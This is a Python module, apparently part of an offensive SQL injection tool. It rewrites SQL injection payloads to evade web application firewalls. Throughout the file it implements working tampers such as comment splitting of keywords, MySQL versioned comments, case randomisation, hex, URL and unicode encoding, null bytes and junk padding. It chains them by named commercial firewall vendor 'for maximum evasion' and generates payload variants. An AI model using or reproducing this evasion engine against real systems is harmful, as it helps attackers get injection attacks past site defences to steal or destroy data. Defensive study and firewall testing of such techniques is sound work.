"""
Tamper / WAF Bypass Engine
---------------------------
Transforms raw SQLi payloads to evade WAF signatures.
Chains multiple tampers for maximum evasion.

Tampers:
  space2comment    — replaces spaces with /**/
  space2dash       — replaces spaces with --\n
  case_randomize   — rAnDoM cAsE on SQL keywords
  hex_encode       — encodes string values as hex
  url_encode       — double/triple URL encoding
  unicode_escape   — unicode bypass
  comment_inject   — injects inline comments between keywords
  versioned_comment— MySQL versioned comments /*!50000 SELECT*/
  between_replace  — replaces = with BETWEEN
  null_byte        — inserts null bytes
  scientific_int   — 1 becomes 1e0
  buffer_overflow  — adds long junk prefix
  whitespace_alt   — tabs, newlines, carriage returns instead of spaces
  concat_split     — splits strings with CONCAT()
"""

import random
import string
import urllib.parse
import re


# SQL keywords for transformation
SQL_KEYWORDS = [
    "SELECT", "UNION", "FROM", "WHERE", "AND", "OR", "INSERT", "UPDATE",
    "DELETE", "DROP", "CREATE", "TABLE", "DATABASE", "HAVING", "ORDER",
    "GROUP", "BY", "LIMIT", "OFFSET", "JOIN", "NULL", "IS", "NOT",
    "LIKE", "IN", "BETWEEN", "EXISTS", "CASE", "WHEN", "THEN", "ELSE",
    "END", "CAST", "CONVERT", "CHAR", "ASCII", "SUBSTRING", "LENGTH",
    "COUNT", "VERSION", "DATABASE", "USER", "SLEEP", "BENCHMARK",
    "WAITFOR", "DELAY", "EXEC", "EXECUTE", "XP_CMDSHELL", "SP_",
    "INFORMATION_SCHEMA", "SYS", "SYSOBJECTS",
]


def space2comment(payload: str) -> str:
    """Replace spaces with /**/ comment blocks."""
    return payload.replace(" ", "/**/")


def space2dash(payload: str) -> str:
    """Replace spaces with -- newline (MySQL comment trick)."""
    return payload.replace(" ", " -- \n")


def space2plus(payload: str) -> str:
    """Replace spaces with + (URL context)."""
    return payload.replace(" ", "+")


def space2whitespace_alt(payload: str) -> str:
    """Replace spaces with tab/newline/CR alternating."""
    alts = ["\t", "\n", "\r", "\x0b", "\x0c"]
    result = ""
    i = 0
    for ch in payload:
        if ch == " ":
            result += alts[i % len(alts)]
            i += 1
        else:
            result += ch
    return result


def case_randomize(payload: str) -> str:
    """Randomize case of SQL keywords."""
    result = payload
    for kw in sorted(SQL_KEYWORDS, key=len, reverse=True):
        pattern = re.compile(re.escape(kw), re.IGNORECASE)
        def rand_case(m):
            return "".join(
                c.upper() if random.random() > 0.5 else c.lower()
                for c in m.group()
            )
        result = pattern.sub(rand_case, result)
    return result


def comment_inject(payload: str) -> str:
    """Inject /**/ between SQL keyword characters."""
    result = payload
    for kw in sorted(SQL_KEYWORDS, key=len, reverse=True):
        if kw in result.upper():
            # Split keyword with comment: SE/**/LECT
            split_pos = random.randint(1, len(kw) - 1)
            broken = kw[:split_pos] + "/**/" + kw[split_pos:]
            result = re.sub(re.escape(kw), broken, result, flags=re.IGNORECASE, count=1)
    return result


def versioned_comment(payload: str) -> str:
    """
    Wrap SQL in MySQL versioned comment: /*!50000 PAYLOAD */
    Only MySQL executes the content — other DBs treat it as comment.
    """
    # Wrap keywords in versioned comments
    result = payload
    for kw in ["SELECT", "UNION", "FROM", "WHERE", "AND", "OR"]:
        result = re.sub(
            r'\b' + kw + r'\b',
            f"/*!50000{kw}*/",
            result, flags=re.IGNORECASE
        )
    return result


def url_encode(payload: str, times: int = 1) -> str:
    """URL encode payload (optionally double/triple encode)."""
    result = payload
    for _ in range(times):
        result = urllib.parse.quote(result, safe="")
    return result


def double_url_encode(payload: str) -> str:
    return url_encode(payload, times=2)


def unicode_escape(payload: str) -> str:
    """Convert ASCII chars to unicode escape sequences."""
    result = ""
    for ch in payload:
        if ch.isalpha():
            result += f"\\u{ord(ch):04x}"
        else:
            result += ch
    return result


def hex_encode_strings(payload: str) -> str:
    """
    Encode string literals in payload as hex.
    'admin' → 0x61646d696e
    """
    def to_hex(m):
        s = m.group(1)
        hex_val = s.encode().hex()
        return f"0x{hex_val}"
    return re.sub(r"'([^']*)'", to_hex, payload)


def between_replace(payload: str) -> str:
    """Replace = comparisons with BETWEEN x AND x."""
    return re.sub(
        r"=\s*(\d+)",
        lambda m: f" BETWEEN {m.group(1)} AND {m.group(1)}",
        payload
    )


def null_byte(payload: str) -> str:
    """Insert null byte before payload."""
    return f"%00{payload}"


def scientific_notation(payload: str) -> str:
    """Replace integer literals with scientific notation: 1 → 1e0"""
    return re.sub(r'\b(\d+)\b', r'\1e0', payload)


def buffer_overflow_prefix(payload: str, length: int = 1000) -> str:
    """Add long junk comment prefix to overflow WAF buffers."""
    junk = "".join(random.choices(string.ascii_letters, k=length))
    return f"/*{junk}*/{payload}"


def concat_split(payload: str) -> str:
    """
    Split string literals using CONCAT().
    'admin' → CONCAT('adm','in')
    """
    def split_str(m):
        s = m.group(1)
        if len(s) < 2:
            return f"'{s}'"
        mid = len(s) // 2
        return f"CONCAT('{s[:mid]}','{s[mid:]}')"
    return re.sub(r"'([^']{2,})'", split_str, payload)


def inline_comment_keyword(payload: str) -> str:
    """UN/**/ION SE/**/LECT style bypass."""
    replacements = {
        "UNION":  "UN/**/ION",
        "SELECT": "SE/**/LECT",
        "INSERT": "IN/**/SERT",
        "UPDATE": "UP/**/DATE",
        "WHERE":  "WH/**/ERE",
        "FROM":   "FR/**/OM",
        "AND":    "A/**/ND",
        "OR":     "O/**/R",
    }
    result = payload
    for kw, rep in replacements.items():
        result = re.sub(r'\b' + kw + r'\b', rep, result, flags=re.IGNORECASE)
    return result


# Registry of all tampers
TAMPERS = {
    "space2comment":      space2comment,
    "space2dash":         space2dash,
    "space2plus":         space2plus,
    "space2whitespace":   space2whitespace_alt,
    "case_randomize":     case_randomize,
    "comment_inject":     comment_inject,
    "versioned_comment":  versioned_comment,
    "url_encode":         url_encode,
    "double_url_encode":  double_url_encode,
    "hex_encode":         hex_encode_strings,
    "between_replace":    between_replace,
    "null_byte":          null_byte,
    "concat_split":       concat_split,
    "inline_comment":     inline_comment_keyword,
    "buffer_overflow":    buffer_overflow_prefix,
}

# Recommended tamper chains per WAF
WAF_TAMPER_CHAINS = {
    "Cloudflare":          ["space2comment", "case_randomize", "inline_comment"],
    "Akamai":              ["versioned_comment", "hex_encode", "space2whitespace"],
    "AWS WAF":             ["space2comment", "url_encode", "case_randomize"],
    "ModSecurity":         ["space2comment", "inline_comment", "comment_inject"],
    "Imperva / Incapsula": ["space2plus", "versioned_comment", "hex_encode"],
    "F5 BigIP ASM":        ["space2whitespace", "case_randomize", "null_byte"],
    "Barracuda":           ["space2comment", "double_url_encode"],
    "Sucuri":              ["space2comment", "hex_encode", "inline_comment"],
    "Generic WAF":         ["space2comment", "case_randomize", "comment_inject"],
    None:                  [],  # no WAF — raw payloads
}


def apply_chain(payload: str, tamper_names: list) -> str:
    """Apply a chain of tampers to a payload."""
    result = payload
    for name in tamper_names:
        fn = TAMPERS.get(name)
        if fn:
            result = fn(result)
    return result


def get_chain_for_waf(waf_name: str) -> list:
    """Get recommended tamper chain for detected WAF."""
    return WAF_TAMPER_CHAINS.get(waf_name, WAF_TAMPER_CHAINS["Generic WAF"])


def tamper_payload(payload: str, waf_name: str = None,
                   custom_chain: list = None) -> str:
    """
    Apply appropriate tampers to a payload.
    If custom_chain provided, use that. Otherwise use WAF-based chain.
    """
    chain = custom_chain or get_chain_for_waf(waf_name)
    if not chain:
        return payload
    return apply_chain(payload, chain)


def generate_variants(payload: str, waf_name: str = None) -> list:
    """
    Generate multiple tampered variants of a payload.
    Returns list of (tamper_chain_name, tampered_payload) tuples.
    """
    variants = [("raw", payload)]

    # WAF-specific chain
    chain = get_chain_for_waf(waf_name)
    if chain:
        tampered = apply_chain(payload, chain)
        variants.append(("waf_chain", tampered))

    # Additional variants
    for combo in [
        ["space2comment", "case_randomize"],
        ["inline_comment", "hex_encode"],
        ["versioned_comment", "space2whitespace"],
        ["space2comment", "comment_inject"],
        ["double_url_encode"],
        ["space2comment", "between_replace"],
    ]:
        try:
            tampered = apply_chain(payload, combo)
            variants.append(("+".join(combo), tampered))
        except Exception:
            pass

    return variants
